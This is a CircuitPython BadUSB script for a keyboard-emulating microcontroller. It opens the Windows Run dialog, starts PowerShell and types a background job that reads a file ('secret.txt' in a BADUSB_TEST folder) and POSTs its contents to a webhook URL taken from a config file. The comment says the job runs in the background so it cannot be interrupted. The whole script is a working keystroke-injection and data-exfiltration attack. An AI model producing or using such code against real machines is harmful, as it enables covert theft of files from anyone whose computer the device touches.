import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

# Read webhook from config file
with open("config.env") as f:
    for line in f:
        if line.startswith("WEBHOOK_URL="):
            WEBHOOK = line.strip().split("=", 1)[1]

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

def fast_write(text, delay=0):
    for char in text:
        layout.write(char)
        time.sleep(delay)

time.sleep(2)

# Open Run dialog
kbd.press(Keycode.WINDOWS, Keycode.R)
kbd.release_all()
time.sleep(0.3)

# Launch PowerShell hidden
fast_write("powershell\n")
time.sleep(0.5)

# Fire payload as background job so it cant be interrupted
cmd = ("Start-Job{$f=[IO.File]::ReadAllText('C:/Users/Just van Thiel/Documents/BADUSB_TEST/secret.txt');iwr '"
    + WEBHOOK +
    "' -Method Post -Body @{content=$f}}\n")

fast_write(cmd)